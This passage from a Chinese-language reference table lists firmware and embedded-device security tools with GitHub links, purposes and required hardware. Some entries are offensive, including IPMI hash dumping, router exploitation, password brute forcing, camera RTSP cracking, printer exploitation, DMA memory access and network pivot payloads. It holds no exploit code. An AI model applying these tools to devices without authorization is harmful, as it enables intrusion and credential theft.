| dumpflash | https://github.com/ohjeongwook/dumpflash | NAND 裸片 dump + OOB 解析 | NAND 读卡器/座子 |
| FirmAE | https://github.com/pr0v3rbs/FirmAE | 全自动固件仿真 | 无 |
| firmadyne | https://github.com/firmadyne/firmadyne | 固件仿真 + 漏洞扫描 | 无 |
| firmware-analysis-toolkit | https://github.com/attify/firmware-analysis-toolkit | firmadyne 一键封装 | 无 |
| fwanalyzer | https://github.com/cruise-automation/fwanalyzer | 按规则做固件基线策略审计 | 无 |
| firmwalker | https://github.com/scriptingxss/firmwalker | 解包后快速搜敏感文件/凭据 | 无 |
| trommel | https://github.com/CERTCC/trommel | 解包目录的字符串/文件系统模糊搜 | 无 |
| IoTGoat | https://github.com/OWASP/IoTGoat | 故意不安全的 OpenWrt 固件（练手/复现） | MIPS 设备或仿真 |
| UEFITool | https://github.com/LongSoft/UEFITool | UEFI 卷/FFS/DXE 查看与替换 | 无 |
| uefi-firmware-parser | https://github.com/theopolis/uefi-firmware-parser | UEFI 结构解析（脚本化） | 无 |
| chipsec | https://github.com/chipsec/chipsec | 写保护/Secure Boot/SPI 描述符检测 | 目标机 root |
| me_cleaner | https://github.com/corna/me_cleaner | Intel ME 区域裁剪 | 编程器回刷 |
| edk2 | https://github.com/tianocore/edk2 | 编译 DXE 驱动/UEFI 应用 | 无 |
| efibootmgr | https://github.com/rhboot/efibootmgr | Linux 改 `Boot####` | 目标机 root |
| efivar | https://github.com/rhboot/efivar | NVRAM 变量读写 | 目标机 root |
| shim | https://github.com/rhboot/shim | 引导链签名/MOK（基线参照） | 无 |
| sbctl | https://github.com/Foxboron/sbctl | Secure Boot 密钥与自签引导器 | 目标机 root |
| tpm2-tools | https://github.com/tpm2-software/tpm2-tools | PCR 读取/事件日志解析 | TPM 2.0 |
| fwupd | https://github.com/fwupd/fwupd | 固件版本盘点与更新通道枚举 | 无 |
| ipmitool | https://github.com/ipmitool/ipmitool | IPMI 全功能（user/sol/sensor/chassis） | BMC 网络可达 |
| nmap | https://github.com/nmap/nmap | `ipmi-*`/`rtsp-*`/`pjl-*` NSE 脚本 | 无 |
| Metasploit | https://github.com/rapid7/metasploit-framework | ipmi_cipher_zero/ipmi_dumphashes/Dahua | 无 |
| pcileech | https://github.com/ufrisk/pcileech | PCIe/USB3380 DMA 内存读写 | FPGA 板或 USB3380-EVK |
| pcileech-fpga | https://github.com/ufrisk/pcileech-fpga | PCILeech 的 FPGA 固件 | FPGA 板 |
| MemProcFS | https://github.com/ufrisk/MemProcFS | 内存 dump 挂成文件系统 | 无 |
| pciutils | https://github.com/pciutils/pciutils | `lspci -vv` 看设备/固件版本 | 无 |
| ethtool | https://github.com/ethtool/ethtool | NIC 固件版本、EEPROM dump | 目标机 root |
| usbguard | https://github.com/USBGuard/usbguard | USB 设备白名单 | 目标机 root |
| facedancer | https://github.com/greatscottgadgets/facedancer | USB 设备侧仿真与 fuzz | GreatFET 等 |
| luna | https://github.com/greatscottgadgets/luna | USB 协议分析/注入 | LUNA 板 |
| lanturtle-modules | https://github.com/hak5/lanturtle-modules | 串接式网络跳板载荷 | LAN Turtle |
| jtagulator | https://github.com/grandideastudio/jtagulator | JTAG/UART 引脚自动定位 | JTAGulator 板 |
| JTAGenum | https://github.com/cyphunk/JTAGenum | Arduino 版 JTAG 引脚扫描 | Arduino |
| openocd | https://github.com/openocd-org/openocd | JTAG/SWD 调试与 flash dump | J-Link/FT2232/Black Magic |
| blackmagic | https://github.com/blackmagic-debug/blackmagic | 自带 GDB server 的探针固件 | Black Magic Probe |
| libsigrok | https://github.com/sigrokproject/libsigrok | 逻辑分析命令行解码（SPI/I2C/UART） | fx2lafw 等分析仪 |
| pulseview | https://github.com/sigrokproject/pulseview | 逻辑分析 GUI + 解码器叠加 | 同上 |
| picocom | https://github.com/npat-efault/picocom | 串口终端（最小依赖） | USB-TTL |
| minicom | https://github.com/Distrotech/minicom | 串口终端（老环境标配） | USB-TTL |
| tio | https://github.com/tio/tio | 串口终端（自动重连） | USB-TTL |
| cameradar | https://github.com/Ullaakut/cameradar | RTSP 路径爆破 + 默认口令 | 无 |
| python-onvif | https://github.com/quatanium/python-onvif | ONVIF 设备/媒体/PTZ 调用 | 无 |
| PRET | https://github.com/RUB-NDS/PRET | 打印机 PJL/PS 面利用 | 9100/631 可达 |
| routersploit | https://github.com/threat9/routersploit | 嵌入式设备/路由器漏洞利用 | 无 |
| hydra | https://github.com/vanhauser-thc/thc-hydra | 通用口令爆破 | 无 |
| esptool | https://github.com/espressif/esptool | ESP32/ESP8266 固件读写 | USB-TTL |
| avrdude | https://github.com/avrdudes/avrdude | AVR 固件读写（ISP/JTAG） | USBasp/Arduino ISP |
| picotool | https://github.com/raspberrypi/picotool | RP2040 BOOTSEL 固件读写 | USB |
| usbboot | https://github.com/raspberrypi/usbboot | BCM/RP2040 免拆机 boot 与 eMMC 访问 | USB |
| radare2 | https://github.com/radareorg/radare2 | 反汇编固件内 MIPS/ARM 二进制 | 无 |
| ghidra | https://github.com/NationalSecurityAgency/ghidra | 反编译找校验函数/注入点 | 无 |
| u-boot | https://github.com/u-boot/u-boot | 引导器源码（改 bootargs/校验逻辑参照） | 无 |
| openwrt | https://github.com/openwrt/openwrt | 社区固件源码（对比厂商改动） | 无 |
| qemu | https://github.com/qemu/qemu | 单二进制仿真（跑固件内 cgi/httpd） | 无 |

（`mmc-utils`、`ipmiutil` 上游在 kernel.org / SourceForge，无 GitHub 主库；本表其余 GitHub 地址均已 `curl -L -o /dev/null -w '%{http_code}'` 校验返回 200。）
